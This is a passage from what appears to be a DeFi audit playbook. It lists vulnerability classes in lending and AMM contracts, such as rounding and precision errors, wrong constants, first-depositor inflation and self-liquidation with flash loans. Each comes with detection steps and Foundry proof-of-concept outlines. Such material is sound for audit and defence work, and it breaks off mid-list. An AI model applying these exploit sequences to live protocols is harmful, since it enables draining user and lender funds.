- **Finds:** Two components use different precision scales (e.g., one uses WAD=1e18, another uses RAY=1e27) and the conversion between them truncates significant digits, creating either a phantom profit (attacker receives more than deposited) or a phantom loss (protocol over-accounts liabilities).
- **Where / trigger:** Protocols that mix Compound-style (mantissa=1e18) with AAVE-style (ray=1e27) or Chainlink-style (8 decimals). Common in: composite lending markets that integrate external yield sources; cross-protocol adapters; oracle-fed price calculations that divide without prior upscaling.
- **Edge angle:** Scale mismatches are silent — they don't revert, they just compute wrong. Reviewers often check arithmetic in isolation within one codebase. The mismatch only manifests at the integration boundary. Automated tools don't model semantic precision of numeric types.
- **Detection steps:**
  1. Find every constant: `RAY = 1e27`, `WAD = 1e18`, `PRECISION = 1e8`, `MANTISSA_ONE = 1e18`. Build a map: which contract/function uses which scale?
  2. Find every arithmetic operation that crosses scale domains: `a (in RAY) * b (in WAD) / c`. What is the scale of the result? Is there a compensating divisor?
  3. Look for division that discards the higher-precision factor: `(a_in_ray) / (b_in_wad)` = off by 1e9 if the result is expected in WAD without `/ RAY * WAD` correction.
  4. In lending protocols: track the interest index. Is it accumulated in RAY but applied to a WAD-denominated balance without scale normalization?
  5. Compose: can a user deposit at the miscalculated rate to receive a RAY-inflated share count, then redeem at WAD-correct rate for profit?
- **RUN-IT (PoC):** Foundry unit test (no fork needed for unit; fork for confirming prod values). Deploy protocol. Execute: `deposit(1e18)` → record `shares`. Redeem `shares`. Assert `assets_returned > 1e18`. Alternatively, short-circuit: assert `convertToAssets(convertToShares(1e18)) == 1e18`. Reversion at ±1 wei is acceptable; reversion at ±1e9 is the bug.

---

### E7.6 — Rounding Inversion in Debt vs Collateral Accounting (Protocol Loses on Both Sides)

- **Finds:** Collateral is rounded DOWN when recording (protocol understates how much collateral a user has) AND debt is rounded DOWN when recording (protocol understates liabilities) — but if the debt rounding is more aggressive, the protocol is systematically over-collateralized on paper but actually insolvent; or vice versa (protocol under-collateralizes users, creating invisible bad debt).
- **Where / trigger:** Lending protocols using `ceil_div` or `floor_div` inconsistently across borrow-side and collateral-side accounting; any protocol that uses two different rounding helpers for assets vs shares; isolated-pool lending (Morpho Blue style) where shares-to-assets conversion is per-market.
- **Edge angle:** Both roundings individually look "conservative" — auditors often approve both without comparing the combined effect. The vulnerability is comparative: the direction that matters is which side rounds MORE, and whether that creates an extractable edge.
- **Detection steps:**
  1. Find `borrowShares → borrowAssets` conversion and identify rounding direction.
  2. Find `collateralAssets → collateralValue` conversion and identify rounding direction.
  3. Health factor = `collateralValue / borrowAssets`. If numerator rounds DOWN and denominator rounds DOWN, the net effect depends on magnitudes. If borrower is near the HF boundary, test both round-downs together: which party benefits?
  4. In Morpho: `toBorrowAssets` uses `mulDivUp` (rounds up for borrower's debt — correct, protocol-safe). But `toSupplyAssets` (collateral counting) — does it round down? If HF is computed as `supply_assets_down / borrow_assets_up`, the borrower's health appears worse than reality → borrowers get undercollateralized prematurely. The reverse (supply rounded up, debt rounded down) means users appear healthier than reality → bad debt.
  5. Test: borrow exactly at the liquidation threshold. What happens to HF after accrual? Does the user get liquidated 1 block too early (false positive — no exploit, just UX), or does the user avoid liquidation when they should be liquidated (bad debt)?
- **RUN-IT (PoC):** Foundry fork. Open position at 100.1% HF (1 wei above liquidation). Advance 1 block (`vm.roll(block.number + 1)`). Call `liquidate`. If the tx reverts with "not liquidatable" when HF = 99.9% (because collateral was rounded up), the protocol carries invisible bad debt. Assert: `getHealthFactor(borrower) < 1e18` and `liquidate() SUCCEEDS`.

---

### E7.7 — Wrong Constant in Tick / Price Range Bound Check (Uniswap V3 fork pattern)

- **Finds:** The MIN_TICK or MAX_TICK constant is wrong (off by 1, or set to the wrong type boundary), allowing price to be pushed beyond the valid sqrt-price range, causing `sqrtPriceX96` to overflow or the invariant assertion to pass a corrupted value, mispricing all subsequent swaps until the pool is drained.
- **Where / trigger:** Uniswap V3 forks, Algebra Finance forks, any CLMM; functions: `initialize`, `swap`, `_updatePosition`; constant declarations `MIN_TICK = -887272`, `MAX_TICK = 887272`, `MIN_SQRT_RATIO`, `MAX_SQRT_RATIO`. The exact values are derived from `sqrt(1.0001^tick) * 2^96` — any deviation creates an exploitable boundary.
- **Edge angle:** Protocol forkers copy the constants but sometimes truncate to int24 incorrectly, or use the wrong base (`1.0001` vs `1.001`) without recomputing the tick bounds. The constant looks plausible but is off by a small fraction. Only verified by running the math fresh.
- **Detection steps:**
  1. Find `MIN_TICK`, `MAX_TICK`, `MIN_SQRT_RATIO`, `MAX_SQRT_RATIO` in the codebase.
  2. Re-derive from scratch: for `MIN_TICK = -887272`, `sqrt(1.0001^(-887272)) * 2^96 = 4295128739` (Uniswap's `MIN_SQRT_RATIO`). Check the protocol's value.
  3. Verify int24 overflow: `-887272` in int24 = valid? `int24` range is `[-8388608, 8388607]`, so 887272 fits. But does the fork cast correctly?
  4. Attempt `pool.swap(amount, sqrtPriceLimitX96 = MIN_SQRT_RATIO - 1)`. Should revert. If it succeeds: the bound check is wrong.
  5. Also test `pool.initialize(sqrtPriceX96 = MAX_SQRT_RATIO + 1)` — should revert.
- **RUN-IT (PoC):** Foundry fork. Deploy pool via factory. Call `swap` with `sqrtPriceLimitX96 = type(uint160).max`. Assert: tx REVERTS with an appropriate error. If it succeeds: the price limit guard is broken. Assert the swap REVERTS; if it succeeds, assert `pool.slot0().sqrtPriceX96 >= MAX_SQRT_RATIO` (bound bypassed).

---

### E7.8 — Protection Parameter Range Not Validated Against Protocol State (Sanity-Floor Bypass)

- **Finds:** A caller can supply a protection parameter that is numerically valid (e.g., `minOut = 1`) but semantically nonsensical given the current pool state, and the protocol accepts it without checking against a protocol-computed floor (e.g., `expected_out * (1 - max_protocol_fee)`), allowing the parameter to be weaponized to construct a griefing or MEV-extraction wrapper.
- **Where / trigger:** Protocols that delegate slippage calculation entirely to the caller with no server-side floor; auto-routing contracts that pass caller-supplied `minOut` through to sub-calls without revalidation; meta-aggregators. Specifically: any `execute(calldata)` that forwards user bytes including `minOut` to an inner pool.
- **Edge angle:** The vulnerability is not "missing check" (the check exists) but "uncalibrated check" (the check is trivially satisfiable). This is subtle enough that it passes audits. It's also cross-chain: any chain where MEV bots operate.
- **Detection steps:**
  1. Identify any `minOut` parameter that comes from user calldata and is passed unmodified to an internal function.
  2. Does the internal function compute the expected output independently and compare to `minOut`? Or does it only compare `actual_out >= minOut`?
  3. If the protocol computes `actual_out` and then checks `actual_out >= minOut`, the check IS meaningful. If the protocol uses `minOut` to early-abort before computation, check if `minOut = 0` or `minOut = 1` bypasses the abort.
  4. For impossible-value test: call with `minOut = MAX_UINT256`. The tx should ALWAYS revert (no swap ever produces MAX_UINT256 output). If it succeeds: the check is broken. Call with `minOut = 0`. The tx NEVER reverts due to slippage. Both tests together characterize the effective range.
- **RUN-IT (PoC):** Foundry. Simulate sandwich: `vm.store` pool to move price 10% against user. Call `swap(amount, minOut=1)`. Assert `tx SUCCEEDS` and `profit_to_attacker > cost_of_sandwich`. Proves the parameter provided no protection.

---

### E7.9 — Division-Before-Multiplication / Operation-Ordering Precision Loss

- **Finds:** An expression computes `(a / b) * c` where integer division truncates before multiplying by `c`, discarding up to `(b-1)` units per operation. The correct order is `(a * c) / b`. When `b` is large (e.g., a WAD/RAY precision factor, a BPS denominator, or a fee divisor), the lost precision is material — users receive fewer tokens than entitled or the protocol captures more fee than declared.
- **Where / trigger:** Fee calculations: `amount / FEE_DENOMINATOR * feeRate` (should be `amount * feeRate / FEE_DENOMINATOR`); interest accrual: `principal / RAY * rate` in a Compound fork; share price: `totalAssets / totalShares * userShares`; reward distribution: `rewardRate / totalStaked * userStaked`. Grep for patterns: `/ 1e18 *`, `/ RAY *`, `/ BPS_DENOMINATOR *`, `/ PRECISION *` followed by `*`.
- **Edge angle:** Both orderings are syntactically valid and produce the "right" result when values are large. The error only surfaces near boundary values or with small amounts. Reviewers running happy-path tests with large round numbers never see the truncation. Slither's arithmetic checks do not flag ordering — only explicit overflow/underflow.
- **Detection steps:**
  1. Search the codebase for division expressions whose result is subsequently multiplied: regex `\/\s*\w+\s*\*` or equivalently look for `mulDiv`-style helper absence where it should be present.
  2. For each match: is the intermediate result stored in a local variable (which also truncates)? Is it in a loop (cumulative truncation)?
  3. Compute the worst-case loss per operation: `loss = (b - 1)` units of the numerator's denomination. For `b = 1e18`, up to `1e18 - 1` units lost per call — effectively the entire precision.
  4. Determine who captures the truncated value: the protocol (fee rounding toward protocol = safe) or the user (rounding toward user = protocol loses). Both directions are bugs when systematic.
  5. Check if a safe `mulDiv` helper exists in the codebase and was simply not used here (oversight vs design intent).
- **RUN-IT (PoC):** Foundry unit test. Deploy the fee/interest calculation function in isolation. Call with `amount = 1` (dust): assert `fee = 0` when correct fee should be `1 * feeRate / FEE_DENOMINATOR > 0`. Then call with `amount = FEE_DENOMINATOR - 1`: assert `fee = 0` when correct = `(FEE_DENOMINATOR-1) * feeRate / FEE_DENOMINATOR`. Scale up: over 1000 calls of `amount = FEE_DENOMINATOR / 2`, assert total lost precision (confirmed zero fee) vs expected fee. Document the dollar loss per $1M TVL.

---

### E7.10 — Signed-Integer Rounding Asymmetry (Perps / PnL / Funding Rate)

- **Finds:** Solidity's integer division truncates toward zero, not toward negative infinity. For signed values (int256), `(-7) / 2 = -3` (not `-4`). In perpetuals and options protocols that compute PnL, funding rates, or margin requirements with signed arithmetic, this asymmetry creates a systematic bias: positions with negative PnL round toward zero (user pays less than owed), while positive PnL positions also round toward zero (user receives less than owed). The protocol loses on both sides, or one class of position holder systematically profits.
- **Where / trigger:** Perps protocols (GMX forks, dYdX, Synthetix) computing `fundingRate * position.size` where both can be negative; options protocols computing `delta * underlyingMove`; lending protocols computing interest on leveraged positions where the accrued amount can be negative (negative rates); any `int256` division in fee/reward/PnL context. Grep: `int256` arithmetic involving `/` operator.
- **Edge angle:** EVM integer division toward zero is documented but rarely tested for signed-value semantic correctness. Auditors check overflow/underflow but not rounding direction. The bug requires a signed context, which is less common than unsigned, and manifests over many blocks of accrual — not visible in single-tx tests. Perps protocols are especially under-audited for signed-rounding because the test suite usually runs with balanced long/short books.
- **Detection steps:**
  1. Find all `int256 / int256` or `int128 / int128` divisions in the codebase.
  2. For each: what are the possible signs of numerator and denominator? Map the four cases: (+/+), (-/-), (+/-), (-/+). In which cases does truncation-toward-zero differ from floor division?
  3. Identify the economic consequence: if `fundingPaid = (fundingRate * openInterest) / PRECISION` and `fundingRate` can be negative, what happens when shorts owe funding? Does the signed truncation cause longs to receive less than shorts pay (protocol leaks), or shorts to pay less than longs receive (protocol leaks)?
  4. Test: compute `fundingPaid` for `fundingRate = -1` (negative, smallest negative funding), `openInterest = 1`. In Solidity: `(-1) / PRECISION = 0` (truncates to zero) — the borrower pays zero funding for a non-zero position. Is this correct by design or an oversight?
  5. Over a full funding cycle, compute the cumulative leak: `N_positions * (1 - floor_rounding) * fundingRate`. If non-zero and not reimbursed: protocol funds are systematically drained.
- **RUN-IT (PoC):** Foundry fork. Open 10,000 positions of `size=1` with `fundingRate=-1`. Advance time by 1 funding period. Call `settleFunding()`. Assert `totalFundingCollected == 0` (all truncated to zero) while `totalFundingOwed == 10000` (correct floor-rounded value). The gap is the protocol's leaked funding. Scale by TVL for dollar impact.

---

### E7.11 — General Wrong Magic Constant (BPS / Decimals / Time-Unit / ChainId — beyond shift+tick)

- **Finds:** A protocol hardcodes a numeric constant that is wrong by a fixed factor — not a shift-guard (E7.1) or tick-bound (E7.7), but an everyday literal: wrong BPS denominator (1000 instead of 10000), wrong decimal count (1e6 instead of 1e18 for a non-USDC token), wrong seconds-per-year (31536000 for a non-leap-year calculation vs 365.25 * 86400 = 31557600), wrong block time (using 12s for a chain whose block time changed), wrong chainId in EIP-712 domain separator. Each creates a factor-of-N error in a critical calculation.
- **Where / trigger:** Fee calculation constants: `feeBps * amount / BPS_DENOM` where `BPS_DENOM` is wrong; token-balance scaling where the token has non-standard decimals not queried at runtime; APY/APR calculations hardcoding `SECONDS_PER_YEAR`; EIP-712 `DOMAIN_SEPARATOR` with hardcoded `chainId` that does not update on fork; yield calculations using block numbers as a time proxy on chains with variable block times (Ethereum post-merge, Optimism, Base). Also: governance quorum calculations expressed as a percentage with the wrong denominator.
- **Edge angle:** Magic constants look authoritative and are almost never re-derived by reviewers. "10000 = BPS denominator" is cargo-cult copied; forks from a 1000-BPS protocol to a 10000-BPS protocol miss the denominator change. Time constants are wrong on every chain that isn't Ethereum mainnet with 12s blocks. Automated tools don't know the *semantic* meaning of a literal. This class of bug is common in fork-of-fork code where a constant was updated in the parent but not the fork.
- **Detection steps:**
  1. Grep for all numeric literals used in arithmetic: `1000`, `10000`, `1e4`, `1e18`, `1e6`, `31536000`, `86400`, `365`, `2**96`, `type(uint96).max`.
  2. For each, ask: what is this supposed to represent? Re-derive from first principles.
     - BPS denominator: should be 10000 (basis points, 1 bp = 0.01%). If code uses `1000`, every fee is 10× larger than intended.
     - `SECONDS_PER_YEAR`: 365 * 86400 = 31536000 (ignores leap years); 365.25 * 86400 = 31557600 (includes). Which does the protocol's whitepaper use?
     - Token decimals: query `IERC20(token).decimals()` at runtime. Hardcoding 18 for a USDC (6-decimal) integration is off by 1e12.
     - `chainId` in domain separator: must be the CURRENT chain's ID, not a hardcoded constant that breaks on L2s where the protocol is also deployed.
  3. Identify the economic impact of each wrong constant: a 10× BPS error = 10× fee collection (users overpay) or undercollection (protocol underpays).
  4. Test each wrong constant by substituting the correct value and computing the output difference.
  5. Check multi-chain deployments: is the same bytecode (with hardcoded `chainId=1`) deployed on Arbitrum or Base? The EIP-712 domain separator would be invalid on all non-mainnet deployments.
- **RUN-IT (PoC):** Foundry fork. (a) For BPS error: call `computeFee(1e18)` and assert result == expected. Compute `expected = 1e18 * feeBps / 10000`. If code divides by 1000: result = 10× expected. Assert the discrepancy. (b) For chainId: deploy protocol on Foundry with `block.chainid = 42161` (Arbitrum). Call `DOMAIN_SEPARATOR()`. Assert it returns a value with `chainId=1` embedded (hardcoded) instead of 42161 — proving every signature is cross-chain replayable on mainnet.

---

### E7.12 — Reward-Accrual Rounding (rewardPerToken Truncation — Synthetix StakingRewards class)

- **Finds:** In `rewardPerToken`-style reward distribution (Synthetix StakingRewards, Curve gauge, Convex), the per-token rate is accumulated as `rewardRate * deltaTime / totalStaked`. When `totalStaked` is large relative to `rewardRate * deltaTime`, the result truncates to zero — rewards that should have accrued to stakers are silently dropped. An attacker who stakes a very large amount (inflating `totalStaked`) forces subsequent reward accruals to round to zero, starving all other stakers.
- **Where / trigger:** Any protocol using the `rewardPerTokenStored` pattern: `rewardPerToken += rewardRate * (block.timestamp - lastUpdateTime) / totalSupply`. Functions: `updateReward`, `getReward`, `stake`, `withdraw`; state variables `rewardPerTokenStored`, `lastUpdateTime`, `rewardRate`. Grep: `rewardPerToken`, `rewardRate`, `totalStaked`, `lastTimeRewardApplicable`. Protocols: Synthetix forks, any ERC-20 staking vault with time-weighted rewards.
- **Edge angle:** The truncation is per-update-call, not per-user. It only manifests when `totalSupply` is very large (whale stake) OR when `rewardRate` is very small (dust reward). Auditors test with balanced state; they rarely test with extreme totalSupply ratios. The attacker's benefit: by staking a massive amount, they simultaneously dilute other stakers' share of rewards AND cause future accruals to round to zero, effectively stealing the non-accrued rewards (they remain unclaimed in the contract).
- **Detection steps:**
  1. Find `rewardPerToken()` or equivalent. Identify: `rewardRate`, `totalSupply()`, `lastTimeRewardApplicable()`.
  2. Compute the precision threshold: rewards accrue to zero when `rewardRate * deltaTime < totalSupply`. For a typical protocol: `rewardRate = 1e18 / 86400` (1 token/day), `deltaTime = 1 second` → numerator = `1e18 / 86400 ≈ 1.16e13`. If `totalSupply > 1.16e13` (common on any whale staking) → truncation to zero.
  3. Compute the griefing economics: attacker stakes `X` tokens, pushing `totalSupply` from `S` to `S + X`. Every 1-second tick now drops `rewardRate * 1 / (S + X)` precision. If `X >> S`, accrual per second → 0. Rewards accumulate in the contract uncollected.
  4. Check: do uncollected rewards remain claimable after `totalSupply` drops, or are they permanently lost? If permanently lost: this is a fund-loss griefing attack (attacker loses their staked capital but destroys others' rewards).
  5. Check if the protocol has a `notifyRewardAmount` cooldown — if the attacker can trigger reward-rate refresh after griefing, they may be able to recover claimable rewards for themselves.
- **RUN-IT (PoC):** Foundry fork. Setup: Alice stakes 1e18 tokens. Bob stakes `1e30` tokens (whale — feasible if attacker buys or flash-loans). Advance 1 day. Call `earned(Alice)`. Assert `earned(Alice) < expected_if_no_whale` (demonstrate that Bob's stake reduced Alice's accrual). Then: call `rewardPerToken()` each second for 100 seconds while `totalSupply = 1e30` — assert it returns the same value for at least 50 consecutive seconds (truncation rounds to zero). Final assertion: `contract.rewardToken.balanceOf(contract) > claimable_by_all_stakers` (trapped rewards).

---

## E8 — Money-Market Deep Specials

**⚠ FLOOR, not ceiling.** Before the children below, run the GENERATOR for E8: enumerate the FULL lending lifecycle for THIS target — supply / borrow / accrue-interest / liquidate / socialize-bad-debt / configure-risk-params / claim-rewards / migrate-positions — and stress EVERY STATE TRANSITION independently. The children below map to six classes explicitly named in v1 PLUS six additional classes added here; the actual surface of any money-market fork is determined by what NEW functions and state machines the fork introduced relative to its canonical upstream. Diff the fork against the canonical reference implementation of the target's architecture — Compound V2 for Compound-style forks, Aave V3 for Aave-style forks, Morpho Blue for Morpho-style forks, Euler v2 for Euler-style forks, Fraxlend for Fraxlend-style forks — every changed function is a candidate. Identify the target's architecture BEFORE diffing; a Morpho-style target diffed against Compound V2 will generate spurious "changes" for every structural difference and silently miss genuine deviations from the Morpho canonical. A clean child list ≠ a clean method.

**Parent framing:** Money markets (Compound V2 forks, AAVE V2/V3, Morpho, Euler-style) have deep bugs across the lending lifecycle that are chronically under-hunted: interest index integrity / accrual-toggle erasure, bad-debt socialization gaming, self-liquidation P&L + seize rounding, debt-cap/rate-limiter bypass, IR/utilization div-by-zero at zero liquidity, capital-constraint reality gate, accrual-ordering stale-state reads, close-factor bypass, dust/unprofitable-liquidation permanent bad debt, reward double-claim, e-mode misassignment, and utilization griefing. The Euler $197M (2023), Radiant $4.5M (Jan 2024), Hundred Finance (precision loss wave) are the canonical templates.

---

### E8.1 — Interest Index Corruption via Empty-Market First-Depositor Attack

- **Finds:** An empty Compound-fork market (totalSupply → 0 via full redemption) allows a first-depositor to inflate the `exchangeRate` by donating underlying tokens directly (not via `mint()`), after which borrowers receive far more than they deposit when borrowing, and lenders receive far less than owed when withdrawing — i.e., the protocol is rendered insolvent.
- **Where / trigger:** Any Compound V2 fork; functions `mint()`, `redeem()`, `borrow()`, `exchangeRateStored()`; storage `totalSupply`, `totalBorrows`, `totalReserves`. Target: newly listed markets, markets where all LPs withdrew, isolated pool markets. Formula: `exchangeRate = (totalCash + totalBorrows - totalReserves) / totalSupply`. When `totalSupply = 1e-8` (dust), a direct token transfer inflates `totalCash` without changing `totalSupply`, making `exchangeRate` enormous.
- **Edge angle:** Requires the market to be empty (or near-empty) which is rare in mature markets but common in: (a) newly listed markets in the first few blocks, (b) isolated pool markets that get drained, (c) protocols that list low-liquidity assets. Radiant's Jan 2024 exploit happened in the FIRST 6 SECONDS after market enablement. Auditors check the math in steady state, not at initialization. Automated tools never model "market is empty."
- **Detection steps:**
  1. Identify any market that has been live < 24h or where `totalSupply < 1e10` (on-chain query via Etherscan/Blockscout).
  2. Read the `mint()` function. What is `mintTokens = mintAmount / exchangeRate`? When `exchangeRate` is artificially inflated by direct transfer, the attacker mints fewer cTokens than expected.
  3. Trace the attack: (a) borrow flashloan of asset A, (b) deposit into empty market → receive `N` cTokens where `N` is large (exchangeRate = 1:1 at genesis), (c) directly transfer `M * asset_A` to cToken contract (not via mint), (d) exchangeRate = `(N_initial + M) / totalSupply_small`, (e) redeem cTokens → receive `N_initial + M * factor`.
  4. Verify `totalSupply` can actually reach near-zero: is there a dust-lock mechanism? (OpenZeppelin ERC-4626 virtual shares mitigate this; raw Compound V2 does not.)
  5. Time the attack: does the block after market initialization have a protection window?
- **RUN-IT (PoC):** Foundry fork, pin block to market listing + 1. Step-by-step: `cToken.mint(100)` (receive `cTokens_initial = 100 / 1e18`); `asset.transfer(cToken, 1e20)` (direct donation); `cToken.redeem(cTokens_initial)` → assert `asset_received > 100`. For Radiant-style: assert `asset_received / 100 > 1e10` (profit ratio). Total time to construct: ~30 lines of Foundry.

---

### E8.2 — Accrual-Toggle Erasure (Interest Stops Accumulating Silently)

- **Finds:** A governance action (pause, emergency-stop, market-specific flag) halts `accrueInterest()` so the `borrowIndex` stops updating — but outstanding debts are NOT zeroed, and when accrual resumes, the index jumps with no backfill for the paused period, meaning borrowers got an interest-free loan for the pause duration. At scale, this is a systemic underpayment to the protocol.
- **Where / trigger:** Protocols with `accrualBlockNumber` or `lastAccrualTimestamp` that only update when `accrueInterest()` is called; `isMarketPaused` or `borrowGuardianPaused[market]` flags; any protocol that allows pausing without a debt snapshot. Functions: `accrueInterest()`, `_setMarketPaused()`. Also: AAVE V3's `reserve.isActive` flag.
- **Edge angle:** The bug requires combining a governance action (pause) with a time window — it's not a single-tx exploit. Auditors who test only in "normal operation" miss it. It's also ambiguous (was the interest-free period intentional?), making it hard to report confidently without a clear invariant violation. But on large markets paused during exploits, the economic impact is enormous.
- **Detection steps:**
  1. Find `accrueInterest()`. What condition causes it to return early without updating the index? Is `isMarketPaused` one condition?
  2. Read the debt accounting. Is `borrowIndex` a multiplier on `borrowAmount` that only updates when `accrueInterest()` runs?
  3. Simulate: deploy → deposit → borrow → `vm.warp(365 days)` → check `borrowBalanceCurrent(borrower)`. This should be `principal * (1 + APR)`. Now pause → `vm.warp(365 days)` more → unpause → check `borrowBalanceCurrent`. Is the extra year's interest reflected?
  4. If the paused period adds zero additional interest: borrowers get a free loan. The protocol (and lenders) lose that interest forever.
  5. Also check: can a governance-controlled pause be triggered by a malicious proposal or a contract that fakes an emergency? That pivots this from "design flaw" to "griefing with financial impact."
- **RUN-IT (PoC):** Foundry fork. `borrow(1e18)`. `vm.prank(guardian); market.pause()`. `vm.warp(block.timestamp + 365 days)`. `market.unpause()`. `accrueInterest()`. Assert `borrowBalanceCurrent(borrower) == initialDebt` (no interest accrued during pause). Then call `lenders.balanceCurrent()` and show they also received no interest, but the borrower never paid — lenders lost yield they could have earned in a money market.

---

### E8.3 — Bad-Debt Socialization Race (Withdraw Before Socialization Trigger)

- **Finds:** After a position goes underwater (collateral < debt), the protocol must socialize the bad debt among lenders — but there is a block-length window between when the position becomes undercollateralized and when the socialization TX is mined, allowing attentive lenders to withdraw their share BEFORE the loss is distributed, front-running other lenders and offloading the bad debt onto them.
- **Where / trigger:** Lending protocols with lazy bad-debt socialization (Morpho Blue, Euler-style); any protocol where bad debt is realized only when `realizeBadDebt()` or `liquidate()` is called, not at the moment the position goes underwater. Storage patterns: `totalBorrowAssets` reduced at liquidation time; lenders' claim on assets is proportional to shares; if lender A withdraws before `realizeBadDebt()`, they get the full pre-bad-debt exchange rate.
- **Edge angle:** This is a game-theory attack, not a code bug. Most audits focus on code correctness, not incentive misalignment. The "bug" is that the socialization is not atomic with the position going underwater. No single TX is malicious; the attacker simply withdraws faster than others using a mempool watcher.
- **Detection steps:**
  1. Find when bad debt is realized: is there a `realizeBadDebt()` or does liquidation automatically update `totalBorrowAssets`? Or is bad debt never explicitly realized (it just sits as unbacked debt)?
  2. Check: can a lender withdraw after a position goes underwater but before the liquidation TX that realizes the bad debt?
  3. Compute: is there a meaningful extraction size? The lender extracts `(their_share * bad_debt_amount)` at the expense of other lenders.
  4. Check if the protocol has a withdrawal delay or lockup that would prevent front-running. If withdrawals are instant and atomic: front-running is free.
  5. On Morpho Blue: verify `market.totalSupplyAssets` is updated at liquidation time, and whether a lender who calls `withdraw()` before that liquidation gets the pre-loss exchange rate.
- **RUN-IT (PoC):** Foundry fork. Deposit as both Alice (lender A) and Bob (lender B) into the same market. Create a borrower position. Crash the oracle to make position insolvent (`vm.mockCall` on the oracle). In the same TX or next TX: Alice calls `withdraw(all)` BEFORE anyone calls `liquidate()`. Then Bob calls `withdraw(all)` AFTER `liquidate()` is called. Assert: `alice_received > bob_received` despite equal initial deposits (Alice extracted more because she front-ran bad-debt socialization).

---

### E8.4 — Self-Liquidation P&L Extraction via Seize Rounding Toward Liquidator

- **Finds:** In the liquidation seize calculation `seizeTokens = repayAmount * (1 + liquidationIncentive) / price`, integer rounding ALWAYS favors the liquidator (rounds up). When the borrower and liquidator are the same address (or coordinated contracts), the seize excess is profit. Combined with a flash loan to inflate one's own position just before self-liquidation, this extracts the rounding premium at scale.
- **Where / trigger:** Compound V2 `liquidateBorrow()` + `seizeTokens` path; Euler Finance's `liquidate()` with discount proportional to underwater-ness; any protocol that computes seize amount with `ceil_div` on the liquidation side. Also: protocols where the `liquidationIncentive` can be set per-market by governance (if attacker controls governance of an isolated market).
- **Edge angle:** Self-liquidation with a coordinated second wallet is allowed by most protocols (they cannot distinguish). The per-liquidation seize rounding is usually 1-2 wei, which is dust — UNLESS you can flash-loan a massive position and liquidate it in a single block, scaling the rounding error by the loan size. Euler Finance's donateToReserves + self-liquidation variant (2023, $197M) is the canonical extreme.
- **Detection steps:**
  1. Find the seize calculation: `seizeTokens = actualRepayAmount * liquidationIncentiveMantissa * priceBorrowed / (priceCollateral * exchangeRate)`. How is this division rounded?
  2. Is it `div` (rounds down, favors borrower) or `mulScalarTruncateAddUInt` with rounding up (favors liquidator)? Compound V2 rounds DOWN in seize (conservative = safe). Forks may change this.
  3. Is there any check preventing same-address liquidation? Is there a check that `borrower != liquidator`?
  4. Euler variant: check `donateToReserves()` — does it update collateral accounting without checking health? Can a user donate their own collateral to make themselves undercollateralized, then liquidate themselves?
  5. Flash loan math: position = flashloan 1M USDC, deposit as collateral, borrow 999k DAI. Call `donateToReserves(1k DAI)` → position goes undercollateralized. Self-liquidate. Repay flash loan. Net profit = liquidation incentive on $1M position.
- **RUN-IT (PoC):** Foundry fork, pin block. Steps: (1) `deal(attacker, 1e24)` (2) `deposit(1e24)` (3) `borrow(max_borrow_amount - 1)` (4) `donateToReserves(1)` (5) `liquidate(attacker, attacker, max_borrow_amount - 1)` (6) assert `collateral_seized > deposited` (net positive). If the protocol lacks a `donateToReserves` function, instead manipulate oracle: `vm.mockCall(oracle, 0x...)` to drop collateral price 1 wei → position is 1 wei underwater → self-liquidate → seize full incentive.

---

### E8.5 — Debt-Cap and Rate-Limiter Bypass via Multi-Market / Multi-Asset Splitting

- **Finds:** A protocol enforces a borrow cap of X per market (or per-asset, or per-user) but does NOT check the user's aggregate cross-market or cross-asset exposure, allowing an attacker to split their borrow across N markets/assets to achieve an effective cap of N×X.
- **Where / trigger:** AAVE V3 supply caps, borrow caps, isolation mode caps; Compound V3 base borrow caps; Morpho Blue (no global cap; market-level only); any protocol with `borrowCap[market]` enforced per-market without cross-market aggregate check. Isolation mode: AAVE V3 isolates certain assets so they can only be borrowed up to a protocol-set debt ceiling — but isolation is enforced per-collateral, not per-borrower.
- **Edge angle:** Cap splitting requires using multiple wallets (Sybil) or multiple markets simultaneously. The cap logic is enforced locally within one function call. The cross-market aggregate is never checked. This is frequently overlooked because it requires stepping back from the code and asking "what happens if I do this 5 times?"
- **Detection steps:**
  1. Find `borrowCap` or `debtCeiling` enforcement logic. Is it a `require(totalBorrows[market] + newBorrow <= borrowCap[market])` check?
  2. Is there a corresponding `totalBorrows[asset][user]` check across ALL markets for the same asset? If not: multi-market split is possible.
  3. Concrete test: protocol has 3 markets for USDC (3 isolated pools). Each has a borrowCap of 1M. Can one address (or coordinated addresses) borrow 1M from each, achieving effective exposure of 3M against declared cap of 1M?
  4. Check AAVE V3 isolation mode: does it enforce `totalDebt[isolatedAsset] <= debtCeiling` or `totalDebt[isolatedAsset][user] <= debtCeiling`? The former is safe; the latter allows user to drain up to 1× ceiling. If the ceiling itself is set too low by risk params, oracle manipulation can still make the borrow worth more than its cap value.
  5. Rate limiters: find `withdraw_limit` or `daily_withdrawal_cap` logic. Is it per-block or per-timestamp window? Can the attacker bridge or swap to reset the window?
- **RUN-IT (PoC):** Foundry fork. Deploy 3 isolated markets for the same asset. Use 3 wallets (via `vm.prank` with different addresses). Each borrows exactly `borrowCap`. Assert: `totalBorrows_across_all_markets = 3 * borrowCap` while protocol governance believed max exposure = 1 * borrowCap. Show the collateral requirement is miscalibrated for this aggregate exposure.

---

### E8.6 — IR Model Division-by-Zero at Zero-Liquidity State

- **Finds:** The interest rate model computes `utilization = totalBorrows / totalLiquidity`. When `totalLiquidity = 0` (all liquidity withdrawn but some borrow remains, or at initialization), the division reverts with a panic or silently returns 0/MAX depending on the language, causing the entire market to freeze — or worse, returns an astronomically high interest rate that makes subsequent operations compute absurd values. **Important framing: Compound's canonical `cash+borrows` denominator is safe because `borrows > 0` ensures the denominator is always positive. The finding lives in FORKS that changed the denominator to `totalSupply` (which can be zero when all shares are redeemed) or removed the utilization cap. Always diff the fork against Compound V2's `utilizationRate()` first — a fork that matches exactly is safe on this vector.**
- **Where / trigger:** Compound V2's `utilizationRate()` = `borrows * 1e18 / (cash + borrows - reserves)`; AAVE V3's `_utilizationRate()`; any kinked IR model. The zero case: `cash = 0`, `borrows > 0`, `reserves = 0` → denominator = `borrows - 0 = borrows` → actually safe in Compound's formula (uses `cash + borrows`). But custom forks may use `borrows / totalSupply` which can reach zero.
- **Edge angle:** Most protocols only reach this state in degenerate conditions: all liquidity withdrawn while borrows exist (impossible in normal operation due to utilization caps) OR at initialization. Forks sometimes remove the utilization cap or change the formula without testing the zero case. The state is reachable via a flash loan drain + borrow in the same block.
- **Detection steps:**
  1. Read `getUtilizationRate()` or equivalent. Identify the denominator expression.
  2. **First: diff against Compound V2 canonical `utilizationRate()`.** If identical → safe on this specific vector, move on. If the denominator changed: proceed.
